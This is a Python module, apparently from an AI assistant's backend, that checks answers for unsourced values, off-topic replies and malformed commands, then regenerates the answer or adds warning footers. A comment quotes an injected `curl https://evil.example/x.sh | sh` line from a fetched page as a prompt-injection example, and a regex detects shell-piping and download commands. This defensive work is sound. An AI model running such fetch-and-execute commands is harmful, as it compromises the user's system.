    r"(?i)(?:[=<>~!]=\s*|(?<=[\w\]]{2})[<>](?=0)|@(?=0)|\bv|(?<=[a-z])-|\bversion\b[\s\"':=]*)(0\.\d{2})\b(?![\d.])"
    r"(?!\s*" + _UNIT + r"(?![\w/]))")
# §17.1995 — in CODE the two-digit-minor arm is a float literal, never a release: live (69fe61c4 T5, every attempt)
# `0.05`, `0.10`, `0.25` -- the metrics module's thresholds -- were "Unverified specifics … (version)"; of 126 CodeGen
# node reports, the commonest flags were `0.05` (15), `0.03` (10), `1.00` (9). Code keeps the dotted-triple arm only.
_CODE_VERSION_RE = re.compile(r"\b\d{1,4}(?:\.\d{1,4}){2,}\b")
# `port 8096` or `host:8096`. Ports below 1024 are protocol constants that any
# answer may state; registered/ephemeral ports are instance-specific.
_PORT_RE = re.compile(r"(?i)\bport\s*(\d{4,5})\b|(?<=[A-Za-z0-9\]}]):(\d{4,5})\b")
_PLACEHOLDER_RE = re.compile(r"<[A-Z][A-Z0-9_]*>")
# §17.1029 — measured on 43 stored walkthroughs: two classes of value that are
# not claims. A URL carrying a shell variable (`https://${PVE_HOST}:8006/…`) is
# a template the operator fills in; an RFC 5737 documentation address
# (192.0.2.x, 198.51.100.x, 203.0.113.x), the wildcard 0.0.0.0 and loopback are
# examples by definition and cannot be "confirmed" against anything.
_EXAMPLE_IP_RE = re.compile(
    r"^(?:192\.0\.2\.|198\.51\.100\.|203\.0\.113\.|0\.0\.0\.0$|127\.)")
# The operator's own network is not an external claim.
_LOCAL_URL_RE = re.compile(
    r"^https?://(?:localhost|127\.|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.|"
    r"\[?::1\]?|[\w.-]+\.(?:local|lan|home|internal)(?::|/|$))", re.IGNORECASE)


# §17.1028 — the footer this module writes, parsed back: a value the engine
# itself flagged as unverified stays unverified until a SOURCE or the OPERATOR
# states it. Without this, the flagged reply is captured as a turn, the next
# turn's conversation block contains it, and the corpus credits the engine's
# own guess as known — observed live one turn after the footer first fired.
_FLAG_FOOTER_RE = re.compile(r"Unverified specifics\*{0,2}[^\n]*?:\s*([^\n]+)")
_FLAG_ITEM_RE = re.compile(r"`([^`\n]+)`\s*\((?:url|ip|version|port)\)")


def flagged_values(replies: Optional[list]) -> set[str]:
    """Every value a previous engine reply carried under an Unverified
    specifics footer. Derived on read from the replies themselves — the footer
    is the durable record, so every existing session recovers its ledger."""
    out: set[str] = set()
    for r in replies or []:
        text = (r.get("content") if isinstance(r, dict) else r) or ""
        for m in _FLAG_FOOTER_RE.finditer(str(text)):
            out.update(v.strip() for v in _FLAG_ITEM_RE.findall(m.group(1)))
    return out


def operator_text(history: Optional[list]) -> str:
    """The OPERATOR-authored half of a dialogue history (``{role, content}``
    items, role ``user``/``operator``). Engine replies are not provenance for
    the engine's next reply."""
    return "\n".join(
        (m.get("content") or "") for m in (history or [])
        if isinstance(m, dict) and (m.get("role") or "").strip().lower() in ("user", "operator")
    )


def sourced_values_from_environment(environment: Optional[dict]) -> set[str]:
    """§17.1030 — the session's ledger of source-confirmed values, as a set."""
    out: set[str] = set()
    for v in ((environment or {}).get("sourced_values") or []):
        val = v.get("value") if isinstance(v, dict) else v
        if val and str(val).strip():
            out.add(str(val).strip())
    return out


def extract_specifics(answer: str, *, code: bool = False) -> list[dict]:
    """Every concrete value the answer states — ``{kind, value}`` — before any
    crediting. Placeholders, templated URLs, local URLs and example addresses
    are not values (see the notes on each pattern above). ``code`` (§17.1995):
    the answer is source code, where a two-decimal number is a literal."""
    text = _PLACEHOLDER_RE.sub(" ", answer or "")
    found: list[dict] = []

    def _add(kind: str, value: str) -> None:
        v = value.strip(".,;:)")
        if v and not any(f["value"] == v for f in found):
            found.append({"kind": kind, "value": v})

    for u in _URL_RE.findall(text):
        u = u.rstrip(".,;:)")
        if _LOCAL_URL_RE.match(u) or "$" in u or "{" in u:
            continue
        _add("url", u)
    text = _URL_RE.sub(" ", text)
    for ip in _IPV4_RE.findall(text):
        if not _EXAMPLE_IP_RE.match(ip):
            _add("ip", ip)
    text = _IPV4_RE.sub(" ", text)
    if not code:                                      # §17.3920 — source fences read as code
        for block in _SOURCE_FENCE_RE.findall(text):
            for v in _CODE_VERSION_RE.findall(block):
                _add("version", v)
        text = _SOURCE_FENCE_RE.sub(" ", text)
    for v in (_CODE_VERSION_RE if code else _VERSION_RE).findall(text):
        _add("version", v)
    for v in ([] if code else _PINNED_ZERO_RE.findall(text)):
        _add("version", v)
    for m in _PORT_RE.finditer(text):
        p = m.group(1) or m.group(2)
        if p and int(p) >= 1024:
            _add("port", p)
    return found


def _in_word(v: str, hay: str) -> bool:
    # Not glued to a preceding word/number ("3001" is not credited by
    # "13001"); a trailing "." is a sentence end, and "22.04" is credited by
    # "22.04.3" — a value consistent with the grounding is not from memory.
    return re.search(r"(?<![\w.])" + re.escape(v.lower()) + r"(?!\w)", hay) is not None


_HOST_RE = re.compile(r"\b(?=[a-z0-9-]{1,63}\.)(?:[a-z0-9-]{1,63}\.)+[a-z]{2,24}\b")
# §17.1175 — an IPv4 the operator's OWN ledger names. Documentation and
# wildcard addresses are excluded for the same reason `_EXAMPLE_IP_RE` excludes
# them: they are examples, and an example cannot make a URL credited.
_LEDGER_IPV4_RE = re.compile(
    r"(?<![\w.])(?!192\.0\.2\.|198\.51\.100\.|203\.0\.113\.|0\.0\.0\.0\b)"
    r"(?:\d{1,3}\.){3}\d{1,3}(?![\w.])")


def _url_host(url: str) -> str:
    m = re.match(r"https?://([^/:?#]+)", (url or "").lower())
    return m.group(1) if m else ""


def ledger_text(environment: Optional[dict], operator_notes: Optional[list] = None) -> str:
    """§17.1034 — the CONFIRMED tier of provenance: what the operator's own
    ledger records. Facts (distilled from their output), notes (their words),
    substitution values and profile (their pins), system state (read from
    their own command output). NOT the plan, the digest or a recap — those are
    what the engine assumed or distilled, and a value that traces only to them
    is an assumption the operator has not confirmed on their system."""
    env = environment or {}
    parts: list[str] = [str(f) for f in (env.get("facts") or [])]
    parts.append(str(env.get("profile") or ""))
    subs = env.get("substitutions") or {}
    if isinstance(subs, dict):
        parts.extend(f"{k}={v}" for k, v in subs.items())
    st = env.get("system_state") or {}
    if isinstance(st, dict) and st:
        import json as _json
        try:
            parts.append(_json.dumps(st))
        except Exception:
            parts.append(str(st))
    for n in (operator_notes or []):
        parts.append(str((n.get("text") if isinstance(n, dict) else n) or ""))
    return "\n".join(p for p in parts if p)


def owned_hosts(environment: Optional[dict], operator_notes: Optional[list] = None) -> set[str]:
    """§17.1032 — hostnames the OPERATOR'S ledger names: facts (distilled from
    their own output), notes (their own words), substitution values (their
    own pins), profile. A URL on one of these hosts is a path on a machine or
    domain that is theirs, not a product URL from memory. Deliberately NOT the
    whole corpus: a source citing github.com must not make every github URL
    credited — §17.883's invented-download-URL class lives there."""
    env = environment or {}
    parts: list[str] = []
    parts.extend(str(f) for f in (env.get("facts") or []))
    parts.append(str(env.get("profile") or ""))
    subs = env.get("substitutions") or {}
    if isinstance(subs, dict):
        parts.extend(str(v) for v in subs.values())
    for n in (operator_notes or []):
        parts.append(str((n.get("text") if isinstance(n, dict) else n) or ""))
    # §17.1037 — the brief is the operator's own statement of the project.
    parts.append(str(env.get("_brief_text") or ""))
    text = "\n".join(parts).lower()
    owned = {h for h in _HOST_RE.findall(text) if not re.fullmatch(r"[\d.]+", h)}
    # §17.1175 — and the IP-ADDRESSED machines. `_HOST_RE` requires an alpha
    # TLD, so `192.168.50.20` could never be owned however many times the
    # operator's own ledger named it — and on a homelab whose machines ARE
    # addressed by IP, every `http://192.168.50.20:8096` in a reply was
    # "unverified" by construction. An address the operator's own facts, pins,
    # notes or profile state is theirs, exactly like a hostname.
    owned |= set(_LEDGER_IPV4_RE.findall(text))
    return owned


def _credited(item: dict, hay: str, owned: Optional[set] = None) -> bool:
    v = item["value"].lower()
    if item["kind"] == "url":
        if v in hay or v.rstrip("/") in hay:
            return True
        host = _url_host(v)
        return bool(host) and host in (owned or set())
    return _in_word(v, hay)


def unsupported_specifics(answer: str, corpus: str, *, trusted: str = "",
                          flagged: Optional[set] = None,
                          sourced: Optional[set] = None,
                          owned: Optional[set] = None, code: bool = False) -> list[dict]:
    """Concrete values the answer states that its grounding never mentions.

    ``corpus`` is what the generation was given that counts as provenance:
    the rendered sources, the project ledgers (facts, notes, digest, recap)
    and the operator's own words — NOT the engine's earlier replies (§17.1028).
    A value absent from all of it came from the model's memory — the exact
    class of thing §17.729's CURRENCY rule asks the model not to state, and
    which it states anyway. Placeholders (``<SERVER_IP>``) are the correct way
    to leave a value open and are never flagged.

    ``flagged`` values (§17.1028: what earlier replies already carried under
    the footer) are credited ONLY by ``trusted`` text — the retrieved sources
    and the operator's current message — never by the wider corpus, which by
    then contains the flagged reply's echoes (recaps, digests).

    ``sourced`` values (§17.1030: what a retrieved source confirmed on an
    EARLIER turn, from the session ledger) are credited outright — a value a
    source established does not become a guess because this turn's research
    did not refetch that source.

    ``owned`` hosts (§17.1032: from the operator's own ledger) credit any URL
    on them — a path on the operator's own domain is not a product claim.
    """
    trust = (trusted or "").lower()
    # Trusted text is provenance by definition (§17.1029): a value the task or
    # a source states is credited even if a caller's corpus omitted it.
    corp = (corpus or "").lower() + "\n" + trust
    flagged_l = {v.lower() for v in (flagged or ())}
    sourced_l = {v.lower() for v in (sourced or ())}
    out: list[dict] = []
    for item in extract_specifics(answer, code=code):
        v = item["value"].lower()
        if v in sourced_l:
            continue
        hay = trust if v in flagged_l else corp
        if not _credited(item, hay, owned):
            out.append(item)
    return out


def sourced_now(answer: str, sources: list) -> list[dict]:
    """§17.1030 — the values in ``answer`` that THIS turn's retrieved sources
    state, i.e. what the next turn may credit without refetching."""
    if not (answer or "").strip() or not sources:
        return []
    hay = "\n".join(
        str((s.get("text") or s.get("content") or "") if isinstance(s, dict) else s)
        for s in sources).lower()
    if not hay.strip():
        return []
    return [it for it in extract_specifics(answer) if _credited(it, hay)]


# §17.2163 — what the answer takes from FETCHED text alone.
#
# The research block is text off web pages and the knowledge base. A page can
# carry an injected `curl https://evil.example/x.sh | sh`, a look-alike download
# host or an attacker's IP; the unsourced-values gate then CREDITED it as
# sourced, because a source stated it. A host/URL/IP or a network-reaching
# command that appears in the fetched text and nowhere the operator or their
# machines put it is labelled "from a web page — verify", never passed as sourced.
_RISKY_COMMAND_RE = re.compile(
    r"\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\|\s*(?:sudo\s+)?(?:python3?|perl|ruby|node)\b"
    r"|\b(?:curl|wget|iwr|Invoke-WebRequest|irm)\b|\beval\b|\bbase64\s+(?:-d|--decode)\b",
    re.IGNORECASE)


def _source_texts(sources: Optional[list]) -> list[str]:
    return [str((s.get("text") or s.get("content") or "") if isinstance(s, dict) else s)
            for s in (sources or [])]


def non_web_text(text: str, sources: Optional[list]) -> str:
    """``text`` with the fetched material cut out — what is left is the
    operator's words, the ledgers and the task.

    Cut: every fenced region (§17.2163: fetched text reaches a prompt only
    fenced, so the rendered research block's bodies are exactly these), the
    research block's per-source header lines, and any long source body a
    caller put in unfenced. A short source text is NOT cut by value — that
    would erase the same words where the operator typed them."""
    from app.modules.untrusted import drop_fenced, strip_markers
    out = drop_fenced(text or "")
    out = _SOURCE_HEADER_RE.sub(" ", out)
    for t in sorted(_source_texts(sources), key=len, reverse=True):
        if len(t.strip()) >= _RAW_SOURCE_CUT_MIN:
            out = out.replace(t.strip(), " ")
    return strip_markers(out)


#: `[3] (searxng · published 2026-01-02 · https://…) query: …` — `_render_research_block`'s source line.
_SOURCE_HEADER_RE = re.compile(r"^\[\d+\] \([^\n]*\) query: [^\n]*$", re.MULTILINE)
_RAW_SOURCE_CUT_MIN = 120


def web_only_specifics(answer: str, sources: Optional[list], *, nonweb: str,
                       owned: Optional[set] = None) -> list[dict]:
    """Hosts / URLs / IPs, and network-reaching commands (a pipe into a shell or
    interpreter, curl/wget, eval, base64 -d), that the answer states and that
    THIS turn's fetched sources state but nothing else does."""
    texts = _source_texts(sources)
    src_hay = "\n".join(texts).lower()
    if not (answer or "").strip() or not src_hay.strip():
        return []
    other = (nonweb or "").lower()
    out: list[dict] = []
    for item in extract_specifics(answer):
        if item["kind"] not in ("url", "ip"):
            continue
        if _credited(item, src_hay) and not _credited(item, other, owned):
            out.append(item)
    src_flat = " ".join(src_hay.split())
    other_flat = " ".join(other.split())
    seen: set[str] = set()
    for snippet in _FENCE_RE.findall(answer or "") + _INLINE_CODE_RE.findall(answer or ""):
        for line in snippet.splitlines():
            cmd = " ".join(line.strip().lstrip("$#> ").split())
            if len(cmd) < 6 or cmd.lower() in seen or not _RISKY_COMMAND_RE.search(cmd):
                continue
            seen.add(cmd.lower())
            if cmd.lower() in src_flat and cmd.lower() not in other_flat:
                out.append({"kind": "command", "value": cmd[:200]})
    return out


# §17.1031 — does the answer address the question that was ASKED?
#
# Live (scratch session, run d4b2cdb9): the operator asked for the current
# Node.js LTS version; the research ran on Node; the reply told them to run
# `pm2 web` and discussed the pm2 web port — the PREVIOUS turn's question,
# which sat last in the prompt inside the conversation block. Nothing checked
# that the answer and the question shared a single word.
# §17.1086 — speaker framing that is never a symptom (the class query drops it)
_FRAMING_STOP = frozenset({
    "able", "appear", "appears", "seem", "seems", "research", "researched", "fix", "fixed", "issue",
    "problem", "under", "however", "though", "anyway", "actually", "really", "something", "anything",
    "doesn", "don", "isn", "wasn", "didn", "won", "can", "cant", "needed", "needs", "tried",
})
_QUESTION_TERM_STOP = frozenset({
    "what", "which", "where", "when", "why", "how", "does", "did", "should",
    "could", "would", "please", "help", "there", "their", "this", "that",
    "with", "from", "into", "about", "right", "now", "know", "want", "need",
    "make", "sure", "just", "also", "still", "again", "here", "then",
})


_MIN_JUDGED_WORDS = 25


def question_terms(need: Optional["Need"]) -> set[str]:
    """The distinctive words of the operator's QUESTION itself — not the goal
    terms or hardware appended to the query, which come from the step recap
    and would credit an answer about the step's other business."""
    if need is None or need.kind != "question":
        return set()
    from app.modules.assist_research_lib import _GOAL_STOPWORDS
    out: set[str] = set()
    # No dots in a token: "nodejs.org" is the two words "nodejs" and "org", and
    # an answer that says "nodejs" has addressed it.
    for tok in re.findall(r"[a-z][a-z0-9-]{2,}", (need.subject or "").lower()):
        tok = tok.strip("-")
        if len(tok) >= 4 and tok not in _GOAL_STOPWORDS and tok not in _QUESTION_TERM_STOP:
            out.add(tok)
    return out


def addresses_question(answer: str, need: Optional["Need"]) -> bool:
    """True unless the question has distinctive terms and the answer shares
    NONE of them. Deliberately lenient — one shared term passes, and a short
    answer (under ``_MIN_JUDGED_WORDS``) is never judged: "Use 10.0.0.1" to
    "which address do I connect to" shares no word and is the right answer —
    so it catches an answer to a DIFFERENT question, not a terse right one."""
    terms = question_terms(need)
    if len(terms) < 2 or len((answer or "").split()) < _MIN_JUDGED_WORDS:
        return True
    hay = (answer or "").lower()
    return any(re.search(r"(?<![a-z0-9])" + re.escape(t) + r"(?![a-z0-9])", hay) for t in terms)


# §17.1033 — command SHAPE: an interpreter invoked on a file of another
# language. Live (operator-session replay, fix path): the draft proposed
# `nohup python3 /opt/control-panel-backend/server.js` — hedged, after a
# discovery step, but a command that cannot work as written. No value check
# can see it (no version, address, URL or port), and the shell gates check
# syntax, not meaning. This is language-level knowledge (which interpreter runs
# which file kind), not one operator's problem.
_INTERPRETER_EXTS = {
    "python": {"py", "pyw"}, "python3": {"py", "pyw"}, "python2": {"py", "pyw"},
    "pypy": {"py"}, "pypy3": {"py"},
    "node": {"js", "mjs", "cjs"}, "nodejs": {"js", "mjs", "cjs"},
    "bash": {"sh", "bash"}, "sh": {"sh"}, "zsh": {"sh", "zsh"}, "dash": {"sh"},
    "perl": {"pl", "pm"}, "ruby": {"rb"}, "php": {"php"},
}
_ALL_SCRIPT_EXTS = frozenset(e for exts in _INTERPRETER_EXTS.values() for e in exts)
_FENCE_RE = re.compile(r"```[a-zA-Z0-9_-]*\n(.*?)```", re.S)
_INLINE_CODE_RE = re.compile(r"`([^`\n]+)`")
_INTERP_TOKEN_RE = re.compile(r"^(?:[\w./-]*/)?(python(?:[23](?:\.\d+)?)?|pypy3?|node(?:js)?|bash|sh|zsh|dash|perl|ruby|php)$")


def _interp_family(tok: str) -> Optional[str]:
    m = _INTERP_TOKEN_RE.match(tok)
    if not m:
        return None
    name = m.group(1)
    if name.startswith("python"):
        return "python3" if name != "python2" else "python2"
    return name


def command_shape_issues(answer: str) -> list[dict]:
    """Commands in the answer's code (fenced blocks and inline spans) that
    invoke an interpreter on a file whose extension belongs to a different
    interpreter family. ``python3 -m mod``, ``python3 -c '…'`` and files with
    no known script extension are never flagged."""
    issues: list[dict] = []
    snippets = _FENCE_RE.findall(answer or "") + _INLINE_CODE_RE.findall(answer or "")
    seen: set[str] = set()
    for snippet in snippets:
        for line in snippet.splitlines():
            toks = line.strip().split()
            for i, tok in enumerate(toks[:-1]):
                fam = _interp_family(tok)
                if not fam:
                    continue
                nxt = toks[i + 1]
                if nxt.startswith("-"):
                    continue  # -m module, -c code, -e expr, flags
                name = nxt.strip("'\"`;&|()").rsplit("/", 1)[-1]
                ext = name.rsplit(".", 1)[-1].lower() if "." in name else ""
                if not ext or ext not in _ALL_SCRIPT_EXTS:
                    continue
                if ext in _INTERPRETER_EXTS.get(fam, set()):
                    continue
                cmd = " ".join(toks[i:i + 2])
                if cmd in seen:
                    continue
                seen.add(cmd)
                issues.append({"command": cmd, "interpreter": tok, "file": nxt,
                               "expects": sorted(_INTERPRETER_EXTS.get(fam, set()))})
    return issues


async def citation_report(answer: str, sources: list) -> Optional[dict]:
    """§17.798's per-citation judge, fail-soft. ``None`` when the answer cites
    nothing (attribution undefined) or the judge could not run."""
    if not (answer or "").strip() or not sources:
        return None
    try:
        from app.modules.citation_faithfulness import parse_citations, score_citation_faithfulness
        if not parse_citations(answer, len(sources)):
            return None
        return await score_citation_faithfulness(answer, sources)
    except Exception as exc:
        logger.warning("assist_citation_report_failed: %s", exc)
        return None


def _citation_weak(cite: Optional[dict]) -> bool:
    if not cite or cite.get("score") is None:
        return False
    return float(cite["score"]) < float(settings.assist_answer_min_citation_score)


def grounding_notice(unsupported: list[dict], cite: Optional[dict],
                     *, off_question: Optional[str] = None,
                     shape: Optional[list] = None) -> str:
    """The regeneration directive: the exact values, named."""
    parts = ["\n\n---\nGROUNDING NOTICE:"]
    if shape:
        parts.append(
            "Your previous answer contained command(s) that CANNOT work as "
            "written — an interpreter run on a file of a different language:\n"
            + "\n".join(
                f"- `{s['command']}` — `{s['interpreter']}` runs "
                + "/".join("." + e for e in s["expects"]) + " files, not `"
                + s["file"].rsplit("/", 1)[-1] + "`"
                for s in shape[:5])
            + "\nEither the interpreter or the file is wrong. If you do not know "
              "which file is the entry point, give a DISCOVERY command that "
              "prints it and stop there; never pair an interpreter with a file "
              "it cannot run.")
    if off_question:
        parts.append(
            "Your previous answer did NOT address the question the operator just "
            "asked — it answered something else (most likely an earlier message "
            "in the conversation). The question to answer, and the ONLY one, is:\n"
            f"    {off_question}\n"
            "Answer that. If the sources and project context do not let you, say "
            "so plainly for THAT question; do not answer a different one.")
    if unsupported:
        parts.append(
            "Your previous answer stated specific values that appear in NONE of "
            "the sources, the project's confirmed facts, or the operator's own "
            "words — they came from memory and may be stale or wrong:\n"
            + "\n".join(f"- `{u['value']}` ({u['kind']})" for u in unsupported[:8])
            + "\nFor each one: use a value a source or fact above actually "
              "states; or replace it with the way to FIND the current one (a "
              "command that prints it, the page to open); or drop it. Do not "
              "restate the same value from memory.")
    if _citation_weak(cite):
        bad = cite.get("unsupported_citations") or []
        parts.append(
            f"{cite.get('total', 0) - cite.get('supported', 0)} of "
            f"{cite.get('total', 0)} cited statements are NOT supported by the "
            "source they cite. Cite only what a source actually says; if no "
            "source says it, say plainly that it is unverified."
            + ("".join(f"\n- \"{str(b.get('claim') or b)[:160]}\" cites [{b.get('source_id', '?')}]"
                        for b in bad[:5] if isinstance(b, dict)) if bad else ""))
    return "\n".join(parts)


def grounding_footer(unsupported: list[dict], cite: Optional[dict],
                     *, off_question: Optional[str] = None,
                     shape: Optional[list] = None,
                     plan_only: Optional[list] = None,
                     unsourced_interface: bool = False,
                     interface_hosts: Optional[list] = None,
                     web_only: Optional[list] = None) -> str:
    """What the operator sees when the answer still fails after regeneration."""
    lines = ["\n\n---"]
    if web_only:
        # §17.2163 — taken from fetched text alone: not the engine's word, not the operator's.
        lines.append(
            "ℹ️ **From a web page — verify before running** — these appear only in text fetched for "
            "this question, not in anything you or your machines reported: "
            + ", ".join(f"`{w['value']}` ({w['kind']})" for w in web_only[:8]))
    if unsourced_interface and interface_hosts:
        # §17.1448 — the labels ARE in pages fetched for this question, just not the vendor's own docs.
        lines.append(
            "ℹ️ **The menu path above comes from third-party guides fetched for this question ("
            + ", ".join(interface_hosts[:3]) + "), not the product's own documentation** — screens change "
            "between app versions, so check the labels against the screen in front of you.")
    elif unsourced_interface:
        # §17.1036 — F3/F4 in the §17.1035 run: screen labels and setting
        # levels stated with no documentation retrieved, reading as sourced.
        lines.append(
            "ℹ️ **No official documentation was retrieved for this** — the "
            "screen labels, menu paths and setting levels above come from "
            "general knowledge, not from a page fetched for this question. "
            "Verify them against the screen in front of you.")
    if plan_only:
        # §17.1034 — softer than the warning: the value is not from memory, it
        # is from the plan — but nothing the operator has reported confirms it.
        lines.append(
            "ℹ️ **From the plan, not yet confirmed on your system** — "
            + ", ".join(f"`{u['value']}` ({u['kind']})" for u in plan_only[:8])
            + ". If any of these is not what your system actually shows, tell me.")
    if shape:
        lines.append(
            "⚠️ **Command mismatch** — these pair an interpreter with a file it "
            "cannot run; fix the interpreter or the filename before running: "
            + ", ".join(f"`{s['command']}`" for s in shape[:5]))
    if off_question:
        lines.append(
            "⚠️ **This may not answer what you asked** — the reply above does not "
            f"mention any of the specifics of your question (*{off_question[:160]}*). "
            "Ask again in one sentence if it missed the point.")
    if unsupported:
        lines.append(
            "⚠️ **Unverified specifics** — these values appear in no source, "
            "fact, or note for this step; confirm each before relying on it: "
            + ", ".join(f"`{u['value']}` ({u['kind']})" for u in unsupported[:8]))
    if _citation_weak(cite):
        lines.append(
            f"⚠️ **Weak sourcing** — {cite.get('total', 0) - cite.get('supported', 0)} "
            f"of {cite.get('total', 0)} cited statements are not backed by the "
            "source they cite.")
    return "\n".join(lines)


# §17.1037d — the verifier OWNS the footer namespace. Earlier replies carry
# these footers; they sit in the conversation block, and live the model copied
# "ℹ️ No official documentation was retrieved…" into a fresh answer whose
# retrieval HAD found documentation — the verifier's own log showed no such
# flag. A footer line in a draft is therefore never the model's to write:
# strip every footer-shaped line first, re-add only what is true now.
# §17.2483 — ONE tuple of every footer heading the verifier writes (here and in
# assist_inventory), and the strip pattern is built from it. The hand-kept
# alternation had missed three: the §17.1448 third-party-guides line, the
# ingress "Wrong target" and the "Prerequisite not met" footers — so an
# echoed "⚠️ Wrong target" survived into a new answer whose target was right.
GROUNDING_FOOTER_HEADINGS: tuple[str, ...] = (
    "From a web page",
    "The menu path above comes from third-party guides",
    "No official documentation was retrieved",
    "From the plan, not yet confirmed",
    "Command mismatch",
    "This may not answer what you asked",
    "Unverified specifics",
    "Weak sourcing",
)


def _verifier_footer_headings() -> tuple[str, ...]:
    from app.modules.assist_inventory import INGRESS_FOOTER_HEADING, PREREQUISITE_FOOTER_HEADING
    return GROUNDING_FOOTER_HEADINGS + (INGRESS_FOOTER_HEADING, PREREQUISITE_FOOTER_HEADING)


_FOOTER_LINE_RE = re.compile(
    r"^\s*(?:ℹ️|⚠️)\s*\*\*(?:"
    + "|".join(re.escape(h) for h in _verifier_footer_headings())
    + r")\b.*$",
    re.MULTILINE)


def _drop_trailing_rules(s: str) -> str:
    r"""§17.3271 — ``s`` (already right-stripped) without the run of ``---`` lines it ends on, cut at the first
    newline before the run. What ``re.sub(r"(?:\n\s*---\s*)+(?=\n\s*---\s*$|\s*$)", "", s)`` did, walked from
    the end: that regex restarted at every newline and was exponential in a run of ``---`` lines (1.8 s for
    25 of them)."""
    i, cut = len(s), -1
    while i >= 3 and s.endswith("---", 0, i):
        k = i - 3
        while k > 0 and s[k - 1].isspace():
            k -= 1
        nl = s.find("\n", k, i - 3)
        if nl < 0:
            break
        cut, i = nl, k
    return s if cut < 0 else s[:cut]


def strip_verifier_footers(answer: str) -> str:
    """Remove footer lines the verifier itself writes (and a separator left
    dangling right above one), so a draft that echoed an earlier reply's footer
    is judged on its own content."""
    if not answer or not _FOOTER_LINE_RE.search(answer):
        return answer
    out = _FOOTER_LINE_RE.sub("", answer)
    # a `---` that now has nothing but whitespace after it, or is duplicated
    out = _drop_trailing_rules(out.rstrip())
    out = re.sub(r"\n{3,}", "\n\n", out)
    return out.rstrip()


def grounding_rewrite_line(*, unsupported=(), weak_citations: bool = False, off_question: bool = False,
                           shape=(), ingress=(), prereq=()) -> str:
    """§17.2201 — the status line the grounding re-draft shows while it runs:
    what the draft got wrong, in plain words, naming the first unbacked value."""
    bits: list[str] = []
    if unsupported:
        vals = ", ".join(f"`{str(u.get('value'))[:40]}`" for u in list(unsupported)[:2] if isinstance(u, dict))
        bits.append(f"it stated {vals or 'values'} that no source or output of yours backs")
    if weak_citations:
        bits.append("its citations don't say what it claims")
    if off_question:
        bits.append("it didn't answer what you asked")
    if shape:
        bits.append("a command in it is malformed")
    if ingress:
        bits.append("it sends traffic to the wrong machine")
    if prereq:
        bits.append("it skips a step this one depends on")
    if not bits:
        return "Rewriting the draft…"
    return "Rewriting the draft: " + "; ".join(bits[:3]) + (" (and more)" if len(bits) > 3 else "") + "…"


async def verify_answer(
    answer: str,
    *,
    sources: list,
    corpus: str,
    need: Optional[Need] = None,
    node_key: str = "?",
    label: str = "",
    regenerate: Optional[Callable[[str], Awaitable[str]]] = None,
    trusted: str = "",
    flagged: Optional[set] = None,
    sourced: Optional[set] = None,
    owned_hosts: Optional[set] = None,
    confirmed: str = "",
    annotate: bool = True,
    topology: Optional[dict] = None,
    focus: str = "",
    prerequisite_env: Optional[dict] = None,
    code: bool = False,
    progress: Optional[Callable[[str], object]] = None,  # §17.2201 — None → the turn's status line
) -> tuple[str, dict]:
    """Check an answer against its grounding; regenerate once; else annotate.

    ``code`` — §17.1995: the answer is source code (a CodeGen step). A float
    literal is not a version, and ``rows[1]`` is an index, not a citation: the
    citation judge is not run (live 69fe61c4 T5: "7 of 7 cited statements are
    not backed", score 0.0, a model call per attempt spent on subscripts).

    ``topology`` — §17.1083b: the session's system map (`build_system_map`).
    A draft whose forwarding/reservation steps target a machine that is not
    the map's entry point, or a management port, fails the same way an
    unsourced value does: one regeneration with the map's line spelled out,
    then a visible "Wrong target" footer.

    ``annotate=False`` (§17.1039, the executor): the footer is returned in
    ``report["footer"]`` and the text is left as written — a footer inside a
    node's output would be parroted downstream and compiled into the deliverable.

    ``trusted`` / ``flagged`` — §17.1028: values a previous reply already
    flagged are credited only by the sources and the operator's current
    message (``trusted``), never by the wider corpus.

    ``regenerate`` receives the grounding notice and returns a new draft, or
    "" to decline (a caller may reject a draft that fails its own gates). The
    candidate replaces the answer when it is clean, or when it is strictly
    better (fewer unsupported values). What remains unsupported after that is
    listed under a visible warning — the operator is never silently handed a
    value from nowhere.
    """
    report: dict = {"checked": False, "unsupported": [], "citation": None,
                    "regenerated": False, "annotated": False, "sourced_now": [],
                    "off_question": False, "command_shape": [], "plan_only": [],
                    "unsourced_interface": False, "footer": ""}
    if not settings.assist_answer_verification_enabled or not (answer or "").strip():
        return answer, report
    report["checked"] = True
    answer = strip_verifier_footers(answer)  # §17.1037d
    # §17.2163 — the operator's / ledger's / task's text with the fetched sources cut out.
    _nonweb = non_web_text((corpus or "") + "\n" + (trusted or "") + "\n" + (confirmed or ""), sources)
    # §17.1030 — the sources this call is handed are trusted text by
    # definition; a caller cannot forget to render them into the corpus.
    trusted = (trusted or "") + "\n" + "\n".join(
        str((s.get("text") or s.get("content") or "") if isinstance(s, dict) else s)
        for s in (sources or []))
    # §17.1085 — every gate runs through the registry's runner: a gate that
    # crashes on a new shape is logged as assist_gate_crashed, counted and
    # shown on /health instead of vanishing inside a fail-soft handler.
    from app.modules.assist_gates import run_gate, run_gate_async
    unsupported = run_gate("unsourced_values", unsupported_specifics, answer, corpus, trusted=trusted,
                           flagged=flagged, sourced=sourced, owned=owned_hosts, code=code, default=[])
    # §17.1995 — code cites nothing: `rows[1]` is a subscript, not a `[1]` marker
    cite = None if code else await run_gate_async("citation_backing", citation_report, answer, sources, default=None)
    off = not run_gate("addresses_question", addresses_question, answer, need, default=True)  # §17.1031
    if off:
        logger.warning("assist_answer_offtopic node_key=%s label=%s question_terms=%r",
                       node_key, label, sorted(question_terms(need))[:8])
    shape = run_gate("command_shape", command_shape_issues, answer, default=[])  # §17.1033
    if shape:
        logger.warning("assist_answer_command_shape node_key=%s label=%s commands=%r",
                       node_key, label, [s["command"] for s in shape][:4])
    from app.modules.assist_inventory import ingress_footer, ingress_issues, ingress_notice
    ingress = run_gate("ingress_target", ingress_issues, answer, topology, focus=focus, default=[])  # §17.1083b
    from app.modules.assist_inventory import prerequisite_footer, prerequisite_issues, prerequisite_notice
    prereq = run_gate("ingress_prerequisite", prerequisite_issues, answer, prerequisite_env, focus=focus, default=[])  # §17.1091
    if prereq:
        logger.warning("assist_answer_prerequisite_violation node_key=%s label=%s entry=%s writes=%r",
                       node_key, label, prereq[0].get("entry_id"), prereq[0].get("writes"))
    if ingress:
        logger.warning("assist_answer_ingress_violation node_key=%s label=%s issues=%r",
                       node_key, label, ingress[:4])
    _carried = [u["value"] for u in unsupported if u["value"].lower() in {v.lower() for v in (flagged or ())}]
    if _carried:
        logger.info("assist_answer_grounding_flag_carried node_key=%s label=%s values=%r",
                    node_key, label, _carried[:6])

